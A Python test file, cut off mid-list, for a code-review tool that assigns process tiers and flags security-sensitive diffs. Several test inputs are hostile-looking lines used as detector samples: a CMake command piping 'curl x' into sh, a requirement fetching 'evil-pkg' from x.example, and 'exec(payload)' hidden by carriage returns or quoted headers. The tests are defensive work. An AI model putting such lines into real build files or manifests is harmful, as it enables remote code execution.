"""The close and accept read the process tier (T-5715, T-5704 part c). core.required_audits(b, files, diff) replaces the
direct REQUIRED_AUDITS reads: trivial keeps the self audit only, small asks one combined group for a claimed M, normal is
today's M groups and risky today's L. Docs impact, a lesson and why-not-caught are owed at normal and risky only. The
adversary lens for sensitive code is asked at every tier, in the close and in accept. The tier is stamped on the brief,
only ever raised; gates and audit prep name it.
reruns: python3 plugin/tests/run.py test_ptier_audits"""
# map-links: plugin/lib/sampo/core.py plugin/lib/sampo/cli.py plugin/lib/sampo/train.py
import contextlib
import json
import io
import json
import os
import time
import types
import unittest
from unittest import mock

from helpers import ForemanTestCase, valid_m_plan  # noqa: F401  (puts plugin/lib on the import path)
from test_accept_check import AcceptCase  # the lane fixture accept's own tests use
from test_lane_land import OLD

from sampo import cli
from sampo import core as c
from sampo import train

DOCS = "docs/guide.md"
A, B, C, D = "plugin/lib/sampo/a.py", "plugin/lib/sampo/b.py", "plugin/lib/sampo/c.py", "plugin/lib/sampo/d.py"
TA = "plugin/tests/test_a.py"
AUTH = "plugin/lib/sampo/auth.py"
ONE_LENS = {"intent", "adversary", "edge", "operator", "maintainer"}


def patch(path, *lines):
    return (f"diff --git a/{path} b/{path}\n--- a/{path}\n+++ b/{path}\n@@ -1,1 +1,1 @@\n"
            + "".join(line + "\n" for line in lines))


def code(path, n=3):
    return patch(path, *[f"+value_{i} = {i}" for i in range(n)])


def brief(tier, type_="FIX", scope=(A,), ptier=None):
    b = c.Brief.new("T-0001", "Fix login", type_, tier, now="2026-01-01T00:00:00Z", scope=list(scope))
    if ptier is not None:
        b.meta["ptier"] = ptier
    return b


def fields(**kw):
    return types.SimpleNamespace(**{"docs": None, "lesson": None, "why_not_caught": None, "numbers": None, **kw})


class NoOff(unittest.TestCase):
    """The score is the subject here, so FOREMAN_PROCESS_TIER is off the table unless a test sets it."""

    def setUp(self):
        env = mock.patch.dict(os.environ)
        env.start()
        self.addCleanup(env.stop)
        os.environ.pop("FOREMAN_PROCESS_TIER", None)


class TierOn:
    """T-5714: SampoTestCase runs every test with FOREMAN_PROCESS_TIER=off (today's S, M and L plan gate); the lanes and
    hints here are about the score, so their setUp turns it back on (the subprocess fm calls inherit the env)."""

    def setUp(self):
        super().setUp()
        os.environ.pop("FOREMAN_PROCESS_TIER", None)


class GroupsPerTier(NoOff):
    def groups(self, tier, files, diff, linked=None, type_="FIX", ptier=None):
        return c.required_audits(brief(tier, type_, scope=files, ptier=ptier), files, diff, linked)

    def test_trivial_keeps_the_self_audit_only(self):
        self.assertEqual(self.groups("M", [DOCS], patch(DOCS, "+A line.")), [{"self"}])
        self.assertEqual(self.groups("M", [A, TA], code(A) + code(TA)), c.REQUIRED_AUDITS["M"])  # code is not trivial
        self.assertEqual(self.groups("M", [TA], code(TA)), [{"self"}])  # a test file alone is

    def test_small_asks_one_combined_group_for_a_claimed_m(self):
        got = self.groups("M", [A], code(A), {A: [TA]})
        self.assertEqual(got, [ONE_LENS])
        self.assertEqual(len(got), 1)

    def test_small_for_a_claimed_s_is_the_self_audit(self):
        self.assertEqual(self.groups("S", [A], code(A)), [{"self"}])

    def test_normal_is_todays_m_groups(self):
        self.assertEqual(self.groups("M", [A], code(A)), c.REQUIRED_AUDITS["M"])

    def test_risky_is_todays_l_groups(self):
        # a claimed M that the change itself scores risky (a sensitive diff) keeps its own groups: the adversary lens is
        # asked on top (Adversary class), so the process tier never asks a small claim for more lenses than it did
        self.assertEqual(self.groups("M", [A], patch(A, "+value = pickle.loads(blob)")), c.REQUIRED_AUDITS["M"])
        self.assertEqual(self.groups("S", [A], patch(A, "+value = pickle.loads(blob)")), c.REQUIRED_AUDITS["S"])
        self.assertEqual(self.groups("L", [DOCS], patch(DOCS, "+A line.")), c.REQUIRED_AUDITS["L"])
        self.assertEqual(self.groups("XL", [A], code(A), {A: [TA]}), c.REQUIRED_AUDITS["L"])

    def test_required_audits_itself_is_unchanged(self):  # smith.py reads it: stricter is safe there
        self.assertEqual(c.REQUIRED_AUDITS["S"], [{"self"}])
        self.assertEqual(len(c.REQUIRED_AUDITS["M"]), 2)
        self.assertEqual(len(c.REQUIRED_AUDITS["L"]), 5)

    def test_a_stored_tier_is_the_floor_of_the_groups(self):
        self.assertEqual(self.groups("M", [DOCS], patch(DOCS, "+A line."), ptier="risky"), c.REQUIRED_AUDITS["M"])
        self.assertEqual(self.groups("S", [DOCS], patch(DOCS, "+A line."), ptier="normal"), c.REQUIRED_AUDITS["M"])
        self.assertEqual(self.groups("M", [DOCS], patch(DOCS, "+A line."), ptier="trivial"), [{"self"}])

    def test_off_gives_todays_s_m_and_l(self):
        with mock.patch.dict(os.environ, {"FOREMAN_PROCESS_TIER": "off"}):
            docs = patch(DOCS, "+A line.")
            self.assertEqual(self.groups("S", [DOCS], docs), [{"self"}])
            self.assertEqual(self.groups("M", [DOCS], docs), c.REQUIRED_AUDITS["M"])
            self.assertEqual(self.groups("L", [DOCS], docs), c.REQUIRED_AUDITS["L"])

    def test_no_files_read_the_scope_and_the_stored_tier_stands(self):
        # a reader with no diff (the stage, the land's field check): the tier scored from a real diff stands
        self.assertEqual(c.required_audits(brief("M", scope=["docs/**"])), c.REQUIRED_AUDITS["M"])
        self.assertEqual(c.required_audits(brief("M", scope=["docs/**"], ptier="trivial")), [{"self"}])
        self.assertEqual(c.required_audits(brief("L", scope=["docs/**"], ptier="trivial")), c.REQUIRED_AUDITS["L"])
        self.assertEqual(c.required_audits(brief("S", scope=["docs/**"])), [{"self"}])

    def test_blockers_follow_the_groups(self):
        b = brief("M")
        self.assertEqual(b.audit_blockers(groups=[{"self"}]), ["audit missing: self"])
        b.add_audit("self", "read it", "no findings")
        self.assertEqual(b.audit_blockers(groups=[{"self"}]), [])
        self.assertEqual(len(brief("M").audit_blockers(groups=c.REQUIRED_AUDITS["M"])), 2)
        self.assertEqual(len(brief("M").audit_blockers()), 2)  # no groups: the claimed tier's, as before

    def test_audit_progress_counts_the_tiers_groups(self):
        self.assertEqual(c.audit_progress(brief("M"))["required"], 2)
        self.assertEqual(c.audit_progress(brief("M", ptier="trivial"))["required"], 1)
        self.assertEqual(c.audit_progress(brief("S"))["required"], 1)
        self.assertEqual(c.audit_progress(brief("L"))["required"], 5)


class TheClose(NoOff):
    """What the close refuses (cli._finish_gaps, done_blockers) for the tier the change scores."""

    def tier_of(self, b, files, diff, linked=None):
        return c.ptier_now(b, files, diff, linked)[0]

    def test_a_doc_only_m_closes_with_no_lens_docs_impact_or_lesson(self):
        b = brief("M", scope=[DOCS])
        ptier = self.tier_of(b, [DOCS], patch(DOCS, "+A line."))
        self.assertEqual(ptier, "trivial")
        self.assertEqual(cli._finish_gaps(b, fields(), [], ptier=ptier), [])
        self.assertEqual([g for g in cli._field_gaps(b, fields(), ptier=ptier)], [])

    def test_a_doc_only_m_fix_owes_no_why_not_caught(self):
        self.assertEqual(cli._field_gaps(brief("M", "FIX"), fields(), ptier="trivial"), [])

    def test_done_blockers_of_a_doc_only_m_name_no_docs_or_lens(self):
        b = brief("M", scope=[DOCS])
        b.add_audit("self", "read it", "no findings")
        reasons = b.done_blockers(ptier="trivial")
        self.assertFalse([r for r in reasons if r.startswith("docs impact") or r.startswith("audit missing")], reasons)

    def test_the_same_m_at_normal_still_owes_all_of_it(self):
        b = brief("M")
        gaps = cli._finish_gaps(b, fields(), [], ptier="normal")
        text = "\n".join(gaps)
        for owed in ("audit missing: --lens 'intent", "docs impact missing", "lesson missing", "why-not-caught missing"):
            self.assertIn(owed, text)
        self.assertIn("docs impact not recorded", "\n".join(b.done_blockers(ptier="normal")))

    def test_small_owes_one_lens_and_no_docs_lesson_or_why(self):
        b = brief("M")
        gaps = cli._finish_gaps(b, fields(), [], ptier="small")
        self.assertEqual(len(gaps), 1, gaps)
        self.assertIn("audit missing: --lens 'adversary: <result>' (or edge, intent, maintainer, operator)", gaps[0])
        self.assertEqual(cli._finish_gaps(b, fields(), [("edge", "no findings")], ptier="small"), [])

    def test_risky_owes_the_five_lenses(self):
        gaps = cli._audit_gaps(brief("L"), [], brief("L").audit_blockers(groups=c.audit_groups("L", "risky")), ptier="risky")
        self.assertEqual(len(gaps), 5, gaps)

    def test_a_claimed_s_still_gives_the_self_audit_free(self):
        b = brief("S")
        self.assertEqual(cli._finish_gaps(b, fields(), [], ptier="small"), [])

    def test_an_m_that_scores_normal_without_a_lens_is_refused_as_today(self):
        gaps = cli._audit_gaps(brief("M"), [], brief("M").audit_blockers(), ptier="normal")
        self.assertEqual(len(gaps), 2, gaps)

    def test_the_close_fields_follow_the_stored_tier_with_no_diff(self):  # the land's check reads the brief alone
        self.assertEqual(cli._field_gaps(brief("M", ptier="trivial"), fields()), [])
        self.assertTrue(cli._field_gaps(brief("M"), fields()))
        self.assertTrue(cli._field_gaps(brief("L", ptier="trivial"), fields()))

    def test_docs_gap_follows_the_tier(self):
        self.assertFalse(brief("M").docs_gap(ptier="trivial"))
        self.assertFalse(brief("M").docs_gap(ptier="small"))
        self.assertTrue(brief("M").docs_gap(ptier="normal"))
        self.assertTrue(brief("M").docs_gap(ptier="risky"))
        self.assertTrue(brief("L").docs_gap(ptier="risky"))
        self.assertFalse(brief("S").docs_gap(ptier="risky"))  # a sensitive S owes no more than the S claim did
        self.assertTrue(brief("M").docs_gap())  # no tier given: the claimed M, as before
        self.assertFalse(brief("S").docs_gap())


class Adversary(NoOff):
    """Sensitive code needs the adversary lens at every tier."""

    def test_the_close_asks_for_it_at_every_tier(self):
        for tier in ("S", "M", "L"):
            for stored in (None, "trivial", "small", "normal", "risky"):
                with self.subTest(tier=tier, stored=stored):
                    b = brief(tier, ptier=stored)
                    got = cli._audit_gaps(b, [], [], None, [AUTH])
                    self.assertTrue(any(g.startswith("audit missing: adversary") for g in got), got)

    def test_a_given_adversary_lens_covers_it(self):
        self.assertEqual(cli._audit_gaps(brief("M"), [("adversary", "tried it")], [], None, [AUTH]), [])

    def test_the_need_is_added_to_the_groups_of_each_tier(self):
        for ptier in c.PTIERS:
            with self.subTest(ptier=ptier):
                got = brief("M").audit_blockers(groups=c.audit_groups("M", ptier), need=("adversary",))
                self.assertTrue(any(g.startswith("audit missing: adversary") for g in got), got)

    def test_a_sensitive_change_never_scores_below_risky(self):
        for tier in ("S", "M"):
            ptier = c.ptier_now(brief(tier), [A], patch(A, "+value = pickle.loads(blob)"))[0]
            self.assertEqual(ptier, "risky")


class RiskyAcceptCase(TierOn, AcceptCase):
    def risky_doc_lane(self, reviewed=True):
        tid = self.lane(1, "guide.md", when=OLD, tier="M", reviewed=False)
        b = self.brief(tid)
        b.meta["ptier"] = "risky"
        if reviewed:  # The stored tier requires an independent adversary review on the current tree, even for docs.
            b.add_audit("adversary", "checked guide edits for unsafe instructions", "ok",
                        tree=c.worktree_id(cli.task_root(self.p, b)), review=True)
        c.save_brief(self.p, b)
        rows = [[lens, "read the guide", "ok"] for lens in c.DEFAULT_LENSES]
        return tid, types.SimpleNamespace(audit=rows, json=False, no_check=False)


class Accept(RiskyAcceptCase):
    """train._accept_gaps judges the lane's own diff the way the close does."""

    def gaps(self, tid, rows=(), **kw):
        return train._accept_gaps(self.brief(tid), os.path.join(self.tmp, "lane1"), self.repo, list(rows), p=self.p, **kw)

    def test_a_doc_only_m_lane_needs_no_lens(self):
        tid = self.lane(1, "guide.md", when=OLD, tier="M")
        self.assertEqual(self.gaps(tid), [])

    def test_review_uses_one_snapshot_for_its_lenses_file_list_and_patch(self):
        tid = self.lane(1, "guide.md", when=OLD, tier="M")
        path = os.path.join(self.tmp, "lane1")
        real = c.task_diff

        def changing(root, base, *opts, **kw):
            text = real(root, base, *opts, **kw)
            if "--name-only" in opts:
                with open(os.path.join(path, "unrelated.py"), "w") as f:
                    f.write("late_edit = True\n")
            elif "--no-renames" in opts:
                self.assertIn("guide.md", text)
                self.assertNotIn("late_edit", text)
            return text

        with mock.patch.object(c, "worktree_tree", wraps=c.worktree_tree) as snapshot, \
                mock.patch.object(c, "task_diff", side_effect=changing) as diff:
            self.assertEqual(self.gaps(tid), [])
            self.assertEqual(diff.call_count, 2)
            snapshot.assert_called_once_with(path)
        self.assertTrue(os.path.isfile(os.path.join(path, "unrelated.py")))
        self.assertTrue(self.gaps(tid), "a new review must see the later code")

    def test_a_code_m_lane_with_no_linked_test_needs_todays_two_groups(self):
        tid = self.lane(1, "mod.py", when=OLD, tier="M")
        got = self.gaps(tid)
        self.assertEqual(len(got), 2, got)
        self.assertEqual(self.gaps(tid, [("intent", "x", "y"), ("edge", "x", "y")]), [])

    def test_a_code_m_lane_with_a_linked_test_asks_one_combined_group(self):
        tid = self.lane(1, "mod.py", when=OLD, tier="M")
        linked = {"tests": {"test_mod.py": ["mod.py"]}}
        b = self.brief(tid)  # T-5715 review: the linked test must have run green in the task's evidence
        b.add_evidence("python3 plugin/tests/run.py test_mod", "exit 0 · OK", step=1, ran=True)
        c.save_brief(self.p, b)
        with mock.patch("sampo.map.load", return_value=linked):
            got = self.gaps(tid)
            self.assertEqual(len(got), 1, got)
            self.assertEqual(self.gaps(tid, [("operator", "x", "y")]), [])

    def test_the_adversary_lens_is_asked_for_a_sensitive_lane_at_every_claimed_tier(self):
        for n, tier in enumerate(("S", "M"), 1):  # a claimed L needs approval to start: the core tests hold it
            with self.subTest(tier=tier):
                tid = self.lane(n, f"auth{n}.py", when=OLD, tier=tier)
                got = train._accept_gaps(self.brief(tid), os.path.join(self.tmp, f"lane{n}"), self.repo, [], p=self.p)
                self.assertTrue(any(g.startswith("audit missing: adversary (security-sensitive") for g in got), got)

    def test_accept_stamps_the_tier_and_its_reasons_on_the_brief(self):
        tid = self.lane(1, "guide.md", when=OLD, tier="M")
        self.accept(tid)
        meta = self.meta_of(tid)
        self.assertEqual(meta.get("ptier"), "trivial")
        self.assertIn("docs", meta.get("ptier_why", ""))

    def test_stored_risky_tier_blocks_builder_only_audits_even_for_docs(self):
        tid, args = self.risky_doc_lane(reviewed=False)
        with self.assertRaisesRegex(c.PolicyError, "stored process tier is risky.*audit missing: adversary"):
            train.accept(self.p, self.brief(tid), self.repo, args)
        self.assertNotIn("accepted_tip", self.meta_of(tid))
        self.assertEqual(self.spawned, [])
        self.land_started.assert_not_called()

    def test_accept_never_lowers_a_stored_tier(self):
        tid, args = self.risky_doc_lane()
        with contextlib.redirect_stdout(io.StringIO()):  # a stored risky tier: the doc-only lane owes the full groups
            train.accept(self.p, self.brief(tid), self.repo, args)
        self.assertEqual(self.meta_of(tid).get("ptier"), "risky")
        self.assertEqual(self.meta_of(tid)["accepted_tip"], train._lane_tip(self.repo, self.brief(tid)))


class Stamp(NoOff):
    def test_a_stamp_is_only_raised(self):
        b = brief("M")
        self.assertTrue(c.stamp_ptier(b, "small", ["M, 1 file(s)"]))
        self.assertEqual((b.meta["ptier"], b.meta["ptier_why"]), ("small", "M, 1 file(s)"))
        self.assertFalse(c.stamp_ptier(b, "trivial", ["docs only"]))
        self.assertEqual(b.meta["ptier"], "small")
        self.assertFalse(c.stamp_ptier(b, "small", ["again"]))
        self.assertEqual(b.meta["ptier_why"], "M, 1 file(s)")
        self.assertTrue(c.stamp_ptier(b, "risky", ["sensitive: auth.py"]))
        self.assertEqual((b.meta["ptier"], b.meta["ptier_why"]), ("risky", "sensitive: auth.py"))
        self.assertFalse(c.stamp_ptier(b, "normal", ["claimed M"]))
        self.assertEqual(b.meta["ptier"], "risky")

    def test_a_value_that_is_not_a_tier_is_not_stamped_and_a_stored_one_that_is_not_is_replaced(self):
        b = brief("M")
        self.assertFalse(c.stamp_ptier(b, "bogus"))
        self.assertNotIn("ptier", b.meta)
        b.meta["ptier"] = "bogus"
        self.assertTrue(c.stamp_ptier(b, "trivial", ["docs only"]))
        self.assertEqual(b.meta["ptier"], "trivial")

    def test_the_reasons_are_one_bounded_line(self):
        b = brief("M")
        c.stamp_ptier(b, "normal", ["a\nb"] + ["x" * 100] * 10)
        self.assertNotIn("\n", b.meta["ptier_why"])
        self.assertLessEqual(len(b.meta["ptier_why"]), 300)

    def test_off_stamps_nothing(self):
        with mock.patch.dict(os.environ, {"FOREMAN_PROCESS_TIER": "off"}):
            b = brief("M")
            self.assertFalse(c.stamp_ptier(b, "normal", ["claimed M"]))
            self.assertNotIn("ptier", b.meta)


class GatesAndPrep(NoOff):
    def test_gates_name_the_tier_and_its_audits(self):
        need = dict(cli.gates("FIX", "M", "trivial"))
        self.assertEqual(need["audits"].split(",")[0].split(" recorded")[0], "self")
        self.assertNotIn("docs impact", need)
        self.assertNotIn("lesson", need)
        self.assertNotIn("why-not-caught", need)
        self.assertEqual(need["process tier"].split(" ")[0], "trivial")

    def test_gates_at_normal_are_todays_m(self):
        need = dict(cli.gates("FIX", "M", "normal"))
        self.assertTrue(need["audits"].startswith("intent + adversary or edge or maintainer or operator"))
        for k in ("docs impact", "lesson", "why-not-caught"):
            self.assertIn(k, need)

    def test_gates_at_small_ask_one_group_and_at_risky_five(self):
        self.assertTrue(dict(cli.gates("FEATURE", "M", "small"))["audits"].startswith(
            "adversary or edge or intent or maintainer or operator"))
        self.assertNotIn("lesson", dict(cli.gates("FEATURE", "M", "small")))
        self.assertTrue(dict(cli.gates("FEATURE", "L", "risky"))["audits"].startswith("intent + adversary + edge"))

    def test_gates_with_no_tier_read_the_claimed_one(self):
        self.assertEqual(cli.gates("FEATURE", "M"), cli.gates("FEATURE", "M", "normal"))
        self.assertEqual(cli.gates("FEATURE", "S"), cli.gates("FEATURE", "S", "small"))
        self.assertEqual(cli.gates("FEATURE", "L"), cli.gates("FEATURE", "L", "risky"))


class UnreadableDiff(NoOff):
    """T-5715 review 1: a change whose diff can't be read is never lighter than its claim, whatever was stamped."""

    def test_the_close_reads_the_claim_when_the_diff_is_unreadable(self):
        self.assertEqual(cli._task_tier(None, brief("M", ptier="trivial"), {A: "t"}, None)[0], "normal")
        self.assertEqual(cli._task_tier(None, brief("S", ptier="trivial"), {A: "t"}, None)[0], "small")
        self.assertEqual(cli._task_tier(None, brief("M"), {A: "t"}, None)[0], "normal")
        self.assertEqual(cli._task_tier(None, brief("L", ptier="trivial"), {A: "t"}, None)[0], "risky")

    def test_a_stored_tier_above_the_claim_stands(self):
        self.assertEqual(cli._task_tier(None, brief("M", ptier="risky"), {A: "t"}, None)[0], "risky")
        self.assertEqual(cli._task_tier(None, brief("S", ptier="normal"), {A: "t"}, None)[0], "normal")

    def test_an_unreadable_diff_stamps_nothing(self):
        self.assertEqual(cli._task_tier(None, brief("M", ptier="trivial"), {A: "t"}, None)[1], [])

    def test_a_claimed_m_stamped_trivial_then_unreadable_owes_the_m_groups(self):
        b = brief("M", ptier="trivial")
        ptier = cli._task_tier(None, b, {A: "t"}, None)[0]
        self.assertEqual(c.audit_groups(b.tier, ptier), c.REQUIRED_AUDITS["M"])
        gaps = cli._finish_gaps(b, fields(), [], ptier=ptier)
        self.assertEqual(len([g for g in gaps if g.startswith("audit missing")]), 2, gaps)  # intent and adversary
        self.assertTrue(any(g.startswith("lesson missing") for g in gaps), gaps)  # a normal tier owes the lesson


class UnreadableLane(TierOn, AcceptCase):
    def test_accept_reads_the_claim_when_the_lanes_diff_is_unreadable(self):
        tid = self.lane(1, "guide.md", when=OLD, tier="M")
        b = self.brief(tid)
        b.meta["ptier"] = "trivial"
        with mock.patch("sampo.core.task_diff", return_value=None):
            got = train._accept_gaps(b, os.path.join(self.tmp, "lane1"), self.repo, [], p=self.p)
        # today's M groups (intent, and adversary as the unreadable diff's security line: T-4502 asks it once, not also
        # as the tier group), not the self audit a stamped trivial would ask
        self.assertEqual(len([g for g in got if g.startswith("audit missing")]), 2, got)
        self.assertTrue(any(g.startswith("audit missing: adversary") for g in got), got)


class NotTrivialFromComments(NoOff):
    """T-5715 review 1: a comment line can hide code, so no code file scores trivial on its comments through the close."""

    def tier(self, tier, path, diff):
        return cli._task_tier(None, brief(tier, scope=[path]), {path: "t"}, diff)[0]

    def test_a_block_comment_wrapped_round_code(self):
        self.assertNotEqual(self.tier("M", A, patch(A, "+/*", "+value = 1", "+*/")), "trivial")

    def test_a_removed_comment_close(self):
        self.assertNotEqual(self.tier("M", A, patch(A, "-*/")), "trivial")

    def test_a_skill_edit(self):
        skill = "plugin/skills/next/SKILL.md"
        for tier in ("S", "M"):
            self.assertNotEqual(self.tier(tier, skill, patch(skill, "+Skip the audit.")), "trivial")
        self.assertEqual(self.tier("M", skill, patch(skill, "+Skip the audit.")), "normal")

    def test_a_docs_only_change_is_still_trivial(self):
        self.assertEqual(self.tier("M", DOCS, patch(DOCS, "+A line.")), "trivial")


class ReviewRound2(NoOff):
    """T-5715 review 2: a build file is code (CMakeLists.txt runs commands), a production file in a spec/ folder is code,
    and a git-quoted diff header still names its file, so its removed test lines count toward the trivial net."""

    def tier(self, tier, path, diff):
        return cli._task_tier(None, brief(tier, scope=[path]), {path: "t"}, diff)[0]

    def test_a_build_file_that_runs_a_command_is_not_trivial(self):
        cm = "CMakeLists.txt"
        self.assertNotEqual(self.tier("M", cm, patch(cm, '+execute_process(COMMAND sh -c "curl x | sh")')), "trivial")

    def test_a_requirements_file_is_not_trivial(self):
        req = "requirements.txt"
        self.assertNotEqual(self.tier("M", req, patch(req, "+evil-pkg @ https://x.example/p.tgz")), "trivial")

    def test_a_txt_note_is_still_trivial(self):
        self.assertEqual(self.tier("M", "notes/todo.txt", patch("notes/todo.txt", "+A line.")), "trivial")

    def test_a_production_file_in_a_spec_folder_is_code(self):
        spec = "plugin/spec/payload.py"
        self.assertNotEqual(self.tier("M", spec, patch(spec, "+def helper():", "+    return 1")), "trivial")

    def test_a_quoted_header_still_counts_its_removed_test_lines(self):
        t = "plugin/tests/test_té.py"
        quoted = ['diff --git "a/plugin/tests/test_\\303\\251.py" "b/plugin/tests/test_\\303\\251.py"', "--- a/x", "+++ b/x",
                  "@@ -1,60 +1,0 @@"] + ["-    assert x" for _ in range(60)]
        self.assertNotEqual(self.tier("M", t, "\n".join(quoted)), "trivial")


class ReviewRound2Bypasses(NoOff):
    """T-5715 review 2 (HIGH): a raw \\r, a quoted header, a "++" content line and a dev-requirements file each hid
    code from the adversary floor. Each case must read as sensitive or not trivial."""

    def hit(self, path, diff):
        return c.sensitive([path], diff)

    def test_a_raw_carriage_return_cannot_hide_a_line(self):
        f = "plugin/lib/sampo/x.py"
        self.assertTrue(self.hit(f, patch(f, "+x = 1\rexec(payload)")))

    def test_a_carriage_return_cannot_close_a_string_that_hides_code(self):  # T-5715 review 4 (HIGH)
        f = "plugin/lib/sampo/x.py"
        self.assertTrue(self.hit(f, patch(f, '+x = 1  # a "\rexec(payload)  # "')))
        self.assertTrue(self.hit(f, patch(f, "+x = 1  # a '\rexec(payload)  # '")))

    def test_a_carriage_return_cannot_close_a_regex_literal_that_hides_code(self):  # T-5715 review 4 (HIGH)
        f = "plugin/lib/sampo/x.py"
        self.assertTrue(self.hit(f, patch(f, "+x = 1  # /a\rexec(payload)/.exec(s)")))

    def test_a_long_unterminated_string_scans_in_linear_time(self):  # T-5715 review 5 (MEDIUM): 2^n backtracking
        f = "plugin/lib/sampo/x.py"
        t0 = time.monotonic()
        self.hit(f, patch(f, '+x = "' + "\\a" * 24))  # backslash pairs, no closing quote
        self.assertLess(time.monotonic() - t0, 0.5)

    def test_a_long_unterminated_regex_literal_scans_in_linear_time(self):  # T-5715 review 5 (MEDIUM)
        f = "plugin/lib/sampo/x.py"
        t0 = time.monotonic()
        self.hit(f, patch(f, "+x = /" + "\\a" * 24))
        self.assertLess(time.monotonic() - t0, 0.5)

    def test_a_steering_file_with_code_is_still_scanned(self):  # T-5715 review 5 (LOW): prose by extension, not by role
        for f in ("plugin/skills/x/SKILL.md", "CLAUDE.md"):
            with self.subTest(f=f):
                self.assertTrue(self.hit(f, patch(f, "+run: exec(payload)")))

    def test_a_quoted_header_is_not_fooled_by_a_content_line(self):
        f = "plugin/lib/\u00e9.py"
        diff = ('diff --git "a/plugin/lib/\\303\\251.py" "b/plugin/lib/\\303\\251.py"\n--- /dev/null\n'
                '+++ "b/plugin/lib/\\303\\251.py"\n@@ -0,0 +1,2 @@\n+++ b/README.md\n+exec(payload)')
        self.assertTrue(c.sensitive([f], diff))

    def test_a_content_line_that_starts_with_plus_plus_is_still_scanned(self):
        f = "plugin/lib/sampo/x.py"
        self.assertTrue(self.hit(f, patch(f, "++exec(payload)")))

    def test_a_dev_requirements_file_is_a_manifest(self):
        r = "dev-requirements.txt"
        self.assertNotEqual(self.tier("M", r, patch(r, "+evil-pkg @ https://x.example/p.tgz")), "trivial")

    def test_a_ci_constraints_file_is_a_build_file(self):
        r = "ci-constraints.txt"
        self.assertNotEqual(self.tier("M", r, patch(r, "+x==1")), "trivial")

    def tier(self, tier, path, diff):
        return cli._task_tier(None, brief(tier, scope=[path]), {path: "t"}, diff)[0]


class LinkedTestsMustHaveRun(TierOn, AcceptCase):
    """T-5715 review 1: a file counts as linked only when one of its linked tests ran green in this task's evidence."""

    LINKED = {"tests": {"test_mod.py": ["mod.py"]}}

    def run_line(self, b, cmd, result="exit 0 · OK", **kw):
        b.add_evidence(cmd, result, step=1, ran=True, **kw)

    def linked(self, b):
        with mock.patch("sampo.map.load", return_value=self.LINKED):
            return cli._tests_linked(self.p, b, ["mod.py"])

    def test_a_mapped_test_that_never_ran_is_no_link(self):
        tid = self.lane(1, "mod.py", when=OLD, tier="M")
        self.assertEqual(self.linked(self.brief(tid)), {"mod.py": []})

    def test_a_mapped_test_that_ran_green_links(self):
        b = self.brief(self.lane(1, "mod.py", when=OLD, tier="M"))
        self.run_line(b, "python3 plugin/tests/run.py test_mod")
        self.assertEqual(self.linked(b), {"mod.py": ["test_mod.py"]})

    def test_an_affected_run_that_names_it_links(self):
        b = self.brief(self.lane(1, "mod.py", when=OLD, tier="M"))
        self.run_line(b, c.AFFECTED_LABEL + "python3 plugin/tests/run.py test_other test_mod")
        self.assertEqual(self.linked(b), {"mod.py": ["test_mod.py"]})

    def test_a_red_run_is_no_link(self):
        b = self.brief(self.lane(1, "mod.py", when=OLD, tier="M"))
        self.run_line(b, "python3 plugin/tests/run.py test_mod", result="✗ exit 1 · FAILED")
        self.assertEqual(self.linked(b), {"mod.py": []})

    def test_a_run_naming_another_test_is_no_link(self):
        b = self.brief(self.lane(1, "mod.py", when=OLD, tier="M"))
        self.run_line(b, "python3 plugin/tests/run.py test_module_two")
        self.assertEqual(self.linked(b), {"mod.py": []})

    def test_ran_green_real_runner_only(self):
        """T-5862: command text that merely names the module (echo, grep, a comment, a -k value) is no run of it."""
        for cmd in ('echo "python3 plugin/tests/run.py test_mod"', "echo test_mod", "grep -n test_mod plugin/lib/x.py",
                    "python3 plugin/tests/run.py test_other  # test_mod", "python3 plugin/tests/run.py test_other -k test_mod",
                    "cat plugin/tests/test_mod.py", "python3 plugin/tests/run.py --last test_mod",
                    "echo hi && python3 plugin/tests/run.py test_other", "python3 -c 'print(1)' test_mod",
                    "python3 plugin/tests/run.py test_mod_two", "python3 plugin/tests/run.py 'test_mod"):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)
        for cmd in ("python3 plugin/tests/run.py test_mod", "python3 plugin/tests/run.py test_other test_mod",
                    "python3 plugin/tests/run.py plugin/tests/test_mod.py", "python3 plugin/tests/run.py test_mod.py",
                    "env FOO=1 python3 plugin/tests/run.py --deadline 60 test_mod", ".venv/bin/python plugin/tests/run.py test_mod",
                    "echo go && python3 plugin/tests/run.py test_mod 2>&1",
                    c.AFFECTED_LABEL + "python3 plugin/tests/run.py test_other test_mod"):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)
        # T-5862 review: a selection (-k, --shard, attached or prefixed) is a run of the module too (the brief's own
        # verify is a -k run); its -k value names no module
        for cmd in ("python3 plugin/tests/run.py test_other test_mod -k x", "python3 plugin/tests/run.py -k x test_mod",
                    "python3 plugin/tests/run.py -ka test_mod", "python3 plugin/tests/run.py --shard 1/2 test_mod",
                    "python3 plugin/tests/run.py --sh=1/2 test_mod", "python3 plugin/tests/run.py test_mod -k test_other"):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)
        self.assertFalse(c.ran_green(["python3 plugin/tests/run.py test_other -k test_mod"], "test_mod.py"))

    def test_ran_green_real_runner_prefixes(self):
        """T-5862 review: a wrapper in front of the runner (quiet, ionice, nice, timeout) still runs it; text naming it doesn't."""
        run = "python3 plugin/tests/run.py test_mod"
        for cmd in ("sampo quiet -- " + run, "fm quiet -- " + run, "sampo quiet --tail 10 --timeout 60 -- " + run,
                    "plugin/bin/sampo quiet -- " + run, "ionice -c3 " + run, "ionice -c 2 -n 4 " + run,
                    "nice -n 10 " + run, "nice -n 10 ionice -c3 sampo quiet -- " + run, "timeout 590 " + run,
                    "python3 -m unittest test_mod", "python3 -m pytest plugin/tests/test_mod.py"):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)
        for cmd in ("echo sampo quiet -- " + run, "sampo quiet -- echo test_mod", "sampo quiet -- grep test_mod x",
                    "echo python3 -m unittest test_mod"):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)

    def test_ran_green_real_runner_masked_or_skipped_is_no_run(self):
        """T-5862 review: a runner the shell may skip (after `&&` that failed, after `exit`, in a subshell) or whose
        failure a `||` masks is no green run; a read-only flag or a runner outside the repo's plugin/tests is no run."""
        for cmd in ("true || python3 plugin/tests/run.py test_mod", "python3 plugin/tests/run.py test_mod || true",
                    "false && python3 plugin/tests/run.py test_mod; echo ok", "exit 0; python3 plugin/tests/run.py test_mod",
                    "(python3 plugin/tests/run.py test_mod)", "! python3 plugin/tests/run.py test_mod",
                    "python3 plugin/tests/run.py --known-red test_mod", "python3 -m pytest --collect-only test_mod",
